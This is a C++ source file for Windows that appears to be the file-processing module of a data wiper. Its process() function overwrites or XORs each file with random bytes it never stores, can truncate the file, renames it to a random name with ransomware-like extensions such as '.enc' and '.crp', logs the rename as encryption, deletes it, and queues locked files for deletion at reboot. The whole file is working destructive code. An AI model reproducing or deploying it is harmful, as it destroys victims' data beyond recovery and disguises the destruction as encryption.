#include "px.hpp"
#include <bcrypt.h>
#include <algorithm>

namespace {

void fill(uint8_t* b, size_t n) {
    if (!n) return;
    if (BCryptGenRandom(nullptr, b, (ULONG)n, BCRYPT_USE_SYSTEM_PREFERRED_RNG) == 0) return;
    using PFN = BOOLEAN(WINAPI*)(PVOID, ULONG);
    HMODULE a = LoadLibraryW(L"advapi32.dll");
    if (a) {
        auto f = (PFN)GetProcAddress(a, "SystemFunction036");
        if (f) { f(b, (ULONG)n); return; }
    }
    for (size_t i = 0; i < n; ++i) b[i] = (uint8_t)rand();
}

std::wstring pick(const wchar_t* set, size_t n) {
    const size_t k = wcslen(set);
    std::wstring s(n, L'x');
    std::vector<uint8_t> r(n);
    fill(r.data(), n);
    for (size_t i = 0; i < n; ++i) s[i] = set[r[i] % k];
    return s;
}

} // namespace

namespace px::ow {

void stream(uint8_t* b, size_t n) { fill(b, n); }
std::wstring hex(size_t n)   { return pick(L"0123456789abcdef", n); }
std::wstring alpha(size_t n) { return pick(L"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789", n); }
std::wstring ext() {
    static const wchar_t* e[] = { L".bin", L".dat", L".enc", L".px",
                                  L".tmp", L".x0", L".crp", L".blb" };
    return e[rnd(8)];
}
uint32_t rnd(uint32_t bound) {
    uint8_t b[4]{};
    fill(b, 4);
    uint32_t v = (uint32_t)b[0] | ((uint32_t)b[1] << 8) |
                 ((uint32_t)b[2] << 16) | ((uint32_t)b[3] << 24);
    return bound ? v % bound : v;
}

Result process(const std::wstring& path, const Config& c, unsigned long long* bytes) {
    Result r{};
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, nullptr,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        r.err = GetLastError();
        if (!c.dry_run) MoveFileExW(path.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
        return r;
    }

    LARGE_INTEGER sz{};
    GetFileSizeEx(h, &sz);
    const bool empty = (sz.QuadPart == 0);
    if (bytes && !empty) *bytes = (unsigned long long)sz.QuadPart;

    if (!c.dry_run && !empty) {
        const DWORD CH = 1u << 20;
        std::vector<uint8_t> buf(CH);
        for (int p = 0; p < c.passes; ++p) {
            LARGE_INTEGER z{}; SetFilePointerEx(h, z, nullptr, FILE_BEGIN);
            LONGLONG done = 0;
            while (done < sz.QuadPart) {
                DWORD want = (DWORD)std::min<LONGLONG>(CH, sz.QuadPart - done), got = 0;
                if (!ReadFile(h, buf.data(), want, &got, nullptr) || !got) break;
                std::vector<uint8_t> s(got);
                fill(s.data(), got);
                if (c.xor_stream) for (DWORD i = 0; i < got; ++i) buf[i] ^= s[i];
                else              for (DWORD i = 0; i < got; ++i) buf[i]  = s[i];
                LARGE_INTEGER at{}; at.QuadPart = done;
                SetFilePointerEx(h, at, nullptr, FILE_BEGIN);
                DWORD wr = 0;
                WriteFile(h, buf.data(), got, &wr, nullptr);
                done += got;
            }
            FlushFileBuffers(h);
        }
        if (c.truncate) {
            LARGE_INTEGER z{}; SetFilePointerEx(h, z, nullptr, FILE_BEGIN);
            SetEndOfFile(h);
        }
    }
    CloseHandle(h);

    r.final_path = path;
    if (c.rename) {
        std::wstring np = util::join(util::parent(path), hex(32) + ext());
        if (c.dry_run || MoveFileExW(path.c_str(), np.c_str(), MOVEFILE_REPLACE_EXISTING)) {
            r.final_path = np;
            log::manifest(L"enc", path, np);
        }
    }
    if (c.del && !c.dry_run && !DeleteFileW(r.final_path.c_str()))
        r.err = GetLastError();

    r.ok = (r.err == 0 || r.err == ERROR_FILE_NOT_FOUND);
    return r;
}

} // namespace px::ow